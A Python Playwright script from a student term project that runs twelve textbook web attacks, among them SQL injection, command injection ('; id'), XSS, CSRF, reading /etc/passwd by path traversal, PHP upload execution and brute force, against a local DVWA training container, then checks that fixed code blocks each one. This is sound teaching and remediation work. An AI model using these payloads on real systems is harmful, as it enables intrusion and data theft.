"""Produce the evidence screenshots for Term Project Part A.

For every vulnerability this script
  1. runs the textbook attack against DVWA (security level Low) and saves
     images/NN-slug-exploit.png,
  2. swaps our fixed file(s) from code/ into the container, replays the SAME
     attack, checks that normal use still works, and saves
     images/NN-slug-fixed.png,
  3. restores DVWA's original file(s) (checked by SHA-256).

Usage (DVWA must be running: docker compose up -d):
    python dvwa_evidence.py            # all 12
    python dvwa_evidence.py sqli lfi   # only some
"""
from __future__ import annotations

import html
import os
import sys
import time
from urllib.parse import quote

from playwright.sync_api import sync_playwright

from dvwa_lab import (BASE, CHROME, annotate, capture, container_sh, fixed,
                      login, reset_database, shot)

SRC = "vulnerabilities"
RESULTS: list[tuple[str, bool, str]] = []


def check(slug: str, ok: bool, what: str) -> None:
    RESULTS.append((slug, bool(ok), what))
    print(f"  [{'PASS' if ok else 'FAIL'}] {slug}: {what}")


def area(page) -> str:
    return page.locator(".vulnerable_code_area").first.inner_text()


class Dialogs:
    """Record JavaScript alert() calls (proof that injected script ran)."""

    def __init__(self, page):
        self.seen: list[str] = []
        page.on("dialog", self._on)

    def _on(self, d):
        self.seen.append(d.message)
        d.dismiss()

    def reset(self):
        self.seen.clear()


# --------------------------------------------------------------------------- #
# 01 SQL Injection
# --------------------------------------------------------------------------- #
def sqli(page, _):
    payload = "1' OR '1'='1"
    url = f"{BASE}/{SRC}/sqli/?id={quote(payload)}&Submit=Submit"
    page.goto(url)
    check("sqli", area(page).count("First name:") >= 5,
          "payload returns every user")
    shot(page, "01-sqli-exploit", ".vulnerable_code_area")

    with fixed(("01-sqli-fixed.php", f"{SRC}/sqli/source/low.php")):
        page.goto(url)
        check("sqli", "Invalid user ID" in area(page), "fixed: payload rejected")
        shot(page, "01-sqli-fixed", ".vulnerable_code_area")
        page.goto(f"{BASE}/{SRC}/sqli/?id=1&Submit=Submit")
        check("sqli", "First name: admin" in area(page), "fixed: id=1 still works")


# --------------------------------------------------------------------------- #
# 02 Command Injection
# --------------------------------------------------------------------------- #
def cmdi(page, _):
    def run(ip):
        page.goto(f"{BASE}/{SRC}/exec/")
        page.fill("input[name=ip]", ip)
        page.click("input[name=Submit]")
        page.wait_for_load_state("networkidle")

    run("127.0.0.1; id")
    check("cmdi", "uid=" in area(page), "payload runs a second command (id)")
    shot(page, "02-cmdi-exploit", ".vulnerable_code_area")

    with fixed(("02-cmdi-fixed.php", f"{SRC}/exec/source/low.php")):
        run("127.0.0.1; id")
        check("cmdi", "invalid IP" in area(page) and "uid=" not in area(page),
              "fixed: payload rejected")
        shot(page, "02-cmdi-fixed", ".vulnerable_code_area")
        run("127.0.0.1")
        check("cmdi", "127.0.0.1" in area(page) and "invalid" not in area(page),
              "fixed: plain IP still pinged")


# --------------------------------------------------------------------------- #
# 03 Reflected XSS
# --------------------------------------------------------------------------- #
def xss_reflected(page, dialogs):
    url = f"{BASE}/{SRC}/xss_r/?name={quote('<script>alert(1)</script>')}"
    dialogs.reset()
    page.goto(url)
    check("xss-r", dialogs.seen == ["1"], "alert(1) executed")
    annotate(page, "GET /vulnerabilities/xss_r/?name=<script>alert(1)</script> -> alert('1') fired", False)
    shot(page, "03-xss-reflected-exploit", ".vulnerable_code_area")

    with fixed(("03-xss-reflected-fixed.php", f"{SRC}/xss_r/source/low.php")):
        dialogs.reset()
        page.goto(url)
        check("xss-r", not dialogs.seen and "<script>" in area(page),
              "fixed: shown as text, no alert")
        annotate(page, "no alert fired: the input is displayed as plain text", True)
        shot(page, "03-xss-reflected-fixed", ".vulnerable_code_area")


# --------------------------------------------------------------------------- #
# 04 Stored XSS
# --------------------------------------------------------------------------- #
def xss_stored(page, dialogs):
    def sign():
        page.goto(f"{BASE}/{SRC}/xss_s/")
        page.fill("input[name=txtName]", "test")
        page.fill("textarea[name=mtxMessage]", "<script>alert(1)</script>")
        page.click("input[name=btnSign]")
        page.wait_for_load_state("networkidle")
        dialogs.reset()
        page.goto(f"{BASE}/{SRC}/xss_s/")       # a later visitor opens the page

    sign()
    check("xss-s", "1" in dialogs.seen, "stored script runs for every visitor")
    annotate(page, "a later visit to the guestbook ran the stored script: alert('1') fired", False)
    shot(page, "04-xss-stored-exploit", "#main_body")

    reset_database(page)                        # empty the guestbook again
    login(page)
    with fixed(("04-xss-stored-fixed.php", f"{SRC}/xss_s/source/low.php")):
        sign()
        body = page.locator("#main_body").inner_text()
        check("xss-s", not dialogs.seen and "<script>alert(1)</script>" in body,
              "fixed: stored as text, no alert")
        annotate(page, "no alert fired: the message is stored and shown as text", True)
        shot(page, "04-xss-stored-fixed", "#main_body")
    reset_database(page)
    login(page)


# --------------------------------------------------------------------------- #
# 05 DOM XSS
# --------------------------------------------------------------------------- #
def xss_dom(page, dialogs):
    url = f"{BASE}/{SRC}/xss_d/?default={quote('<script>alert(1)</script>')}"
    dialogs.reset()
    page.goto(url)
    check("xss-d", dialogs.seen == ["1"], "alert(1) executed")
    annotate(page, "GET /vulnerabilities/xss_d/?default=<script>alert(1)</script> -> alert('1') fired", False)
    shot(page, "05-xss-dom-exploit", ".vulnerable_code_area")

    with fixed(("05-xss-dom-fixed.php", f"{SRC}/xss_d/index.php")):
        dialogs.reset()
        page.goto(url)
        opts = page.locator("select[name=default] option").all_inner_texts()
        check("xss-d", not dialogs.seen and opts == ["English", "French", "Spanish", "German"],
              "fixed: unknown value ignored, no alert")
        annotate(page, "no alert fired: values outside the allow-list are ignored", True)
        shot(page, "05-xss-dom-fixed", ".vulnerable_code_area")
        page.goto(f"{BASE}/{SRC}/xss_d/?default=French")
        first = page.locator("select[name=default] option").first.inner_text()
        check("xss-d", first == "French", "fixed: ?default=French still works")


# --------------------------------------------------------------------------- #
# 06 CSRF
# --------------------------------------------------------------------------- #
FORGED = (f"{BASE}/{SRC}/csrf/?password_new=hacked&password_conf=hacked"
          "&Change=Change")


def csrf(page, _):
    def victim_clicks():
        # A page on ANOTHER site (here: about:blank) with a disguised link.
        page.set_content(f'<h2>You won a prize!</h2>'
                         f'<a id="go" href="{FORGED}">Claim it here</a>')
        page.click("#go")
        page.wait_for_load_state("networkidle")

    victim_clicks()
    check("csrf", "Password Changed" in area(page), "forged link changed the password")
    annotate(page, f"victim clicked a link on another site: {FORGED.replace(BASE, '')}", False)
    shot(page, "06-csrf-exploit", ".vulnerable_code_area")
    reset_database(page)
    login(page)

    with fixed(("06-csrf-fixed.php", f"{SRC}/csrf/source/low.php"),
               ("06-csrf-fixed-index.php", f"{SRC}/csrf/index.php")):
        victim_clicks()
        check("csrf", "rejected" in area(page) and "Password Changed" not in area(page),
              "fixed: forged link rejected")
        annotate(page, "same forged link: rejected (GET + no valid token)", True)
        shot(page, "06-csrf-fixed", ".vulnerable_code_area")
        # Normal use: the real form (POST + token + current password).
        page.goto(f"{BASE}/{SRC}/csrf/")
        page.fill("input[name=password_current]", "password")
        page.fill("input[name=password_new]", "password")
        page.fill("input[name=password_conf]", "password")
        page.click("input[name=Change]")
        page.wait_for_load_state("networkidle")
        check("csrf", "Password Changed" in area(page), "fixed: real form still works")
    reset_database(page)
    login(page)


# --------------------------------------------------------------------------- #
# 07 File Inclusion
# --------------------------------------------------------------------------- #
def lfi(page, _):
    url = f"{BASE}/{SRC}/fi/?page=../../../../../../etc/passwd"
    page.goto(url)
    check("lfi", "root:x:0:0" in page.content(), "/etc/passwd included")
    page.set_viewport_size({"width": 620, "height": 800})   # wrap passwd lines
    page.screenshot(path=_img("07-lfi-exploit"),
                    clip={"x": 0, "y": 0, "width": 620, "height": 150})
    page.set_viewport_size({"width": 1000, "height": 800})

    with fixed(("07-lfi-fixed.php", f"{SRC}/fi/source/low.php")):
        page.goto(url)
        check("lfi", "File not found" in page.content() and "root:x" not in page.content(),
              "fixed: path rejected")
        shot(page, "07-lfi-fixed", "#main_body")
        page.goto(f"{BASE}/{SRC}/fi/?page=file1.php")
        check("lfi", "File 1" in page.content(), "fixed: file1.php still works")


# --------------------------------------------------------------------------- #
# 08 File Upload
# --------------------------------------------------------------------------- #
def upload(page, _):
    tmp = os.environ.get("TMPDIR", "/tmp")
    php = os.path.join(tmp, "evidence.php")
    with open(php, "w") as f:
        f.write('<?php echo "PHP code inside an uploaded file just ran on the '
                'server (host: " . php_uname("n") . ")"; ?>\n')
    png = os.path.join(tmp, "real-image.png")

    def send(path):
        page.goto(f"{BASE}/{SRC}/upload/")
        page.set_input_files("input[name=uploaded]", path)
        page.click("input[name=Upload]")
        page.wait_for_load_state("networkidle")

    send(php)
    ok = "succesfully uploaded" in area(page)
    page.goto(f"{BASE}/hackable/uploads/evidence.php")
    check("upload", ok and "just ran on the server" in page.content(),
          "uploaded .php executed by the server")
    out = page.inner_text("body")
    page.set_content('<div id="evidence" style="width:760px;padding:10px;'
                     'font:14px monospace;background:#f7f8f8;border:1px solid #333">'
                     '<b>Response of GET /hackable/uploads/evidence.php:</b><br>'
                     f'{html.escape(out)}</div>')
    annotate(page, "the server executed the PHP file we uploaded", False)
    shot(page, "08-upload-exploit", "#evidence")
    container_sh("rm -f /var/www/html/hackable/uploads/evidence.php")

    page.goto(f"{BASE}/dvwa/images/logo.png")    # a real PNG for the normal case
    page.screenshot(path=png, clip={"x": 0, "y": 0, "width": 40, "height": 40})
    with fixed(("08-upload-fixed.php", f"{SRC}/upload/source/low.php")):
        send(php)
        gone = container_sh("ls /var/www/html/hackable/uploads/").find("evidence.php") < 0
        check("upload", "not uploaded" in area(page) and gone, "fixed: .php refused")
        shot(page, "08-upload-fixed", ".vulnerable_code_area")
        send(png)
        check("upload", "successfully uploaded" in area(page), "fixed: real PNG accepted")
    container_sh("cd /var/www/html/hackable/uploads && "
                 "find . -regextype posix-extended -regex './[0-9a-f]{32}\\.(png|jpg)' -delete")


# --------------------------------------------------------------------------- #
# 09 Brute Force
# --------------------------------------------------------------------------- #
WORDLIST = ["123456", "letmein", "qwerty", "admin", "password"]


def brute(page, _):
    def attack():
        lines = []
        for pw in WORDLIST:
            t = time.time()
            r = page.request.get(f"{BASE}/{SRC}/brute/?username=admin"
                                 f"&password={pw}&Login=Login")
            body = r.text()
            if "Welcome to the password protected area" in body:
                res = "LOGGED IN  <-- password found"
            elif "locked" in body:
                res = "account locked"
            else:
                res = "incorrect"
            lines.append(f"try {pw:<9} -> {res:<30} ({time.time() - t:.1f}s)")
        return lines

    lines = attack()
    check("brute", "found" in lines[-1], "password found in 5 tries")
    capture(page, "09-brute-exploit",
            "Automated guessing: GET /vulnerabilities/brute/?username=admin&password=<guess>",
            lines)

    with fixed(("09-brute-fixed.php", f"{SRC}/brute/source/low.php")):
        lines = attack()
        check("brute", all("locked" in l for l in lines[3:]) and "found" not in lines[-1],
              "fixed: locked after 3 failures, correct guess refused")
        capture(page, "09-brute-fixed",
                "Same 5 guesses with the fix (3 failures -> 15-minute lock-out)", lines)
    reset_database(page)
    login(page)
    with fixed(("09-brute-fixed.php", f"{SRC}/brute/source/low.php")):
        r = page.request.get(f"{BASE}/{SRC}/brute/?username=admin&password=password&Login=Login")
        check("brute", "Welcome" in r.text(), "fixed: correct password works when not locked")
    reset_database(page)
    login(page)


# --------------------------------------------------------------------------- #
# 10 Weak Session IDs
# --------------------------------------------------------------------------- #
def weak_id(page, _):
    def three():
        out, vals = [], []
        for i in range(3):
            r = page.request.post(f"{BASE}/{SRC}/weak_id/", form={"x": "1"})
            sc = [h["value"] for h in r.headers_array
                  if h["name"].lower() == "set-cookie" and "dvwaSession" in h["value"]]
            out.append(f"POST /vulnerabilities/weak_id/   (request {i + 1})")
            out.append(f"  Set-Cookie: {sc[0] if sc else '(none)'}")
            vals.append(sc[0].split(";")[0].split("=", 1)[1] if sc else "")
        return out, vals

    out, vals = three()
    check("weak-id", all(v.isdigit() for v in vals)
          and int(vals[2]) - int(vals[1]) == 1 == int(vals[1]) - int(vals[0]),
          "IDs are a counter (n, n+1, n+2)")
    capture(page, "10-weak-id-exploit", "Three session IDs in a row: the next one is obvious", out)

    with fixed(("10-weak-id-fixed.php", f"{SRC}/weak_id/source/low.php")):
        out, vals = three()
        check("weak-id", all(len(v) == 64 for v in vals) and len(set(vals)) == 3
              and "HttpOnly" in out[1] and "SameSite=Strict" in out[1],
              "fixed: 256-bit random IDs with HttpOnly/SameSite")
        capture(page, "10-weak-id-fixed", "Same requests with the fix: random, unguessable IDs", out)


# --------------------------------------------------------------------------- #
# 11 Insecure CAPTCHA
# --------------------------------------------------------------------------- #
def captcha(page, _):
    def skip_captcha():
        # The user edits the page's own form: step 1 -> step 2, then submits.
        page.goto(f"{BASE}/{SRC}/captcha/")
        page.evaluate("""() => {
            const f = document.querySelector('.vulnerable_code_area form');
            f.style.display = '';
            f.querySelector('input[name=step]').value = '2';
            f.querySelector('input[name=password_new]').value  = 'hacked';
            f.querySelector('input[name=password_conf]').value = 'hacked';
            const b = document.createElement('input');
            b.type = 'hidden'; b.name = 'Change'; b.value = 'Change';
            f.appendChild(b); f.submit();
        }""")
        page.wait_for_load_state("networkidle")

    skip_captcha()
    check("captcha", "Password Changed" in area(page), "step=2 skipped the CAPTCHA")
    annotate(page, "form submitted with step=2 and no CAPTCHA answer", False)
    shot(page, "11-captcha-exploit", ".vulnerable_code_area")
    reset_database(page)
    login(page)

    with fixed(("11-captcha-fixed.php", f"{SRC}/captcha/source/low.php")):
        skip_captcha()
        check("captcha", "complete the CAPTCHA first" in area(page)
              and "Password Changed" not in area(page), "fixed: step=2 alone rejected")
        annotate(page, "same request: rejected, the session never solved the CAPTCHA", True)
        shot(page, "11-captcha-fixed", ".vulnerable_code_area")
    reset_database(page)
    login(page)


# --------------------------------------------------------------------------- #
# 12 Authorisation Bypass
# --------------------------------------------------------------------------- #
def authbypass(page, _):
    login(page, "gordonb", "abc123")
    page.goto(f"{BASE}/{SRC}/authbypass/")
    page.wait_for_selector("#user_table tbody tr")
    rows = page.locator("#user_table tbody tr").count()
    check("authbypass", rows >= 5, "non-admin sees and can edit every user")
    annotate(page, "logged in as gordonb (role: user) -- an admin-only page", False)
    shot(page, "12-authbypass-exploit", "#main_body")

    files = (("12-authbypass-authz.php", f"{SRC}/authbypass/source/authz.php"),
             ("12-authbypass-fixed.php", f"{SRC}/authbypass/source/low.php"),
             ("12-authbypass-fixed-change.php", f"{SRC}/authbypass/change_user_details.php"),
             ("12-authbypass-fixed-get.php", f"{SRC}/authbypass/get_user_data.php"))
    with fixed(*files):
        r = page.request.post(f"{BASE}/{SRC}/authbypass/change_user_details.php",
                              data='{"id":1,"first_name":"Gordon","surname":"Was Here"}',
                              headers={"Content-Type": "application/json"})
        api = f"POST change_user_details.php -> HTTP {r.status} {r.text().strip()}"
        page.goto(f"{BASE}/{SRC}/authbypass/")
        check("authbypass", "403 Forbidden" in page.content() and r.status == 403,
              "fixed: page and API refuse gordonb")
        annotate(page, f"logged in as gordonb. Direct API call: {api}", True)
        shot(page, "12-authbypass-fixed", "#main_body")
        login(page)                                  # admin
        page.goto(f"{BASE}/{SRC}/authbypass/")
        page.wait_for_selector("#user_table tbody tr")
        check("authbypass", page.locator("#user_table tbody tr").count() >= 5,
              "fixed: admin still uses the page")


# --------------------------------------------------------------------------- #
def _img(name):
    from dvwa_lab import IMAGES
    IMAGES.mkdir(exist_ok=True)
    return str(IMAGES / f"{name}.png")


SCENARIOS = {
    "sqli": sqli, "cmdi": cmdi, "xss-reflected": xss_reflected,
    "xss-stored": xss_stored, "xss-dom": xss_dom, "csrf": csrf, "lfi": lfi,
    "upload": upload, "brute": brute, "weak-id": weak_id, "captcha": captcha,
    "authbypass": authbypass,
}


def main(argv):
    names = argv or list(SCENARIOS)
    with sync_playwright() as p:
        browser = p.chromium.launch(executable_path=CHROME)
        page = browser.new_page(viewport={"width": 1000, "height": 800},
                                device_scale_factor=2)
        dialogs = Dialogs(page)
        reset_database(page)
        for name in names:
            print(f"== {name}")
            login(page)
            SCENARIOS[name](page, dialogs)
        browser.close()
    failed = [r for r in RESULTS if not r[1]]
    print(f"\n{len(RESULTS) - len(failed)}/{len(RESULTS)} checks passed")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
